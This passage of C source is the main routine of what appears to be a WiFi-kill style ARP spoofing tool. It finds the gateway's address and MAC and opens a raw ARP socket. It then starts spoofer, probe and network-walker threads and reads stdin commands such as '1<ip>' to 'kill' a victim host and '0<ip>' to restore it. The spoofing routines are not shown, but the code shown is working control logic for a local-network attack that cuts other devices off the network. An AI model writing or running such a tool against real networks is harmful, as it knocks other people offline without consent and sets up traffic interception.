    /* self dir, so the log lands beside the executable like before */
    char exe[512];
    ssize_t n = readlink("/proc/self/exe", exe, sizeof exe - 1);
    if (n > 0) {
        exe[n] = 0;
        char *slash = strrchr(exe, '/');
        if (slash) {
            *slash = 0;
            snprintf(g_self_dir, sizeof g_self_dir, "%s", exe);
        }
    }

    /* --- argument parsing (same options as the original) --- */
    for (int i = 1; i < argc; i++) {
        const char *a = argv[i];
        if (strcmp(a, "-V") == 0 || strcmp(a, "--version") == 0) {
            printf("%s\n", WFK_VERSION);
            return 0;
        } else if (strcmp(a, "-h") == 0 || strcmp(a, "--help") == 0) {
            usage();
            return 0;
        } else if (strcmp(a, "-s") == 0 || strcmp(a, "--start-ip") == 0) {
            if (i + 1 < argc) snprintf(g_start_ip, sizeof g_start_ip, "%s", argv[++i]);
        } else if (strcmp(a, "-S") == 0 || strcmp(a, "--stop-ip") == 0) {
            if (i + 1 < argc) snprintf(g_stop_ip, sizeof g_stop_ip, "%s", argv[++i]);
        } else if (a[0] == '-' && a[1] == 'v') {
            for (const char *c = a + 1; *c; c++) if (*c == 'v') g_verbose++;
        } else if (a[0] != '-') {
            if (!want_ip) want_ip = argv[i];
        }
    }
    log_setup();

    if (geteuid() != 0)
        LOG_W("not running as root - raw sockets will fail");

    if (find_device(want_ip) != 0) return 1;

    char dif[IFNAMSIZ] = {0}, dgw[INET_ADDRSTRLEN] = {0};
    if (default_route(dif, dgw) == 0) {
        snprintf(g_gw_ip, sizeof g_gw_ip, "%s", dgw);
    } else {
        /* fall back to the conventional first host on the subnet */
        u32_ip(g_dev.net_u + 1, g_gw_ip);
        LOG_W("no default route, assuming gateway %s", g_gw_ip);
    }
    LOG_I("found gw: [%s]", g_gw_ip);

    if (resolve_mac(g_gw_ip, g_gw_mac) == 0) {
        g_gw_ok = 1;
        char ms[18];
        mac_str(g_gw_mac, ms);
        LOG_I("gateway hw: %s", ms);
    } else {
        LOG_E("get_gw_info() failed - cannot resolve gateway MAC");
    }

    g_spoof_sock = arp_sock();
    if (g_spoof_sock < 0) {
        LOG_E("cannot open raw ARP socket (need root)");
        return 1;
    }

    struct sigaction sa;
    memset(&sa, 0, sizeof sa);
    sa.sa_handler = on_signal;
    sigaction(SIGINT,  &sa, NULL);
    sigaction(SIGTERM, &sa, NULL);
    sigaction(SIGHUP,  &sa, NULL);
    signal(SIGPIPE, SIG_IGN);

    emit("*** PID:%d", (int)getpid());
    LOG_I("[+] ADDR: %s", g_dev.ip);

    pthread_t th_spoof, th_probe, th_walk, th_info;
    pthread_create(&th_spoof, NULL, spoofer_thread, NULL);
    pthread_create(&th_probe, NULL, probe_thread,   NULL);
    pthread_create(&th_walk,  NULL, walker_thread,  NULL);
    pthread_create(&th_info,  NULL, info_thread,    NULL);
    pthread_detach(th_info);

    /* --- command loop on stdin, exactly what WFKService writes --- */
    char line[512];
    while (!g_quit && fgets(line, sizeof line, stdin)) {
        size_t len = strlen(line);
        while (len && (line[len - 1] == '\n' || line[len - 1] == '\r'))
            line[--len] = 0;
        if (!len) continue;

        LOG_D("cmd: [%s]", line);

        if (strcmp(line, "exit") == 0 || strcmp(line, "quit") == 0) {
            g_quit = 1;
            break;
        }
        if (strcmp(line, "stop_search") == 0) {
            g_stop_scan = 1;
            continue;
        }
        if (strcmp(line, "help") == 0) {
            usage();
            continue;
        }

        /* Command forms, exactly what WFKService writes:
         *   "1<ip>"  kill host      (setState true)
         *   "0<ip>"  resurrect host (setState false)
         * A bare "<ip>" is also accepted as kill.
         * The 0/1 prefix must be tested first: bionic's inet_pton accepts
         * leading zeros, so "0192.168.1.5" would otherwise parse as an IP. */
        {
            uint32_t dummy;
            if ((line[0] == '1' || line[0] == '0') &&
                ip_u32(line + 1, &dummy) == 0) {
                if (line[0] == '1') add_victim(line + 1);
                else                del_victim(line + 1);
                continue;
            }
            if (ip_u32(line, &dummy) == 0) {
                add_victim(line);
                continue;
            }
        }
        LOG_W("*** command `%s' not understood :(", line);
    }

    g_quit = 1;
    pthread_join(th_probe, NULL);
    pthread_join(th_walk,  NULL);
    pthread_join(th_spoof, NULL);   /* restores ARP on the way out */

    if (g_spoof_sock >= 0) close(g_spoof_sock);
    if (g_logfd >= 0) close(g_logfd);

    LOG_I("Finishing");
    printf("stopped\n");
    fflush(stdout);
    return 0;
}
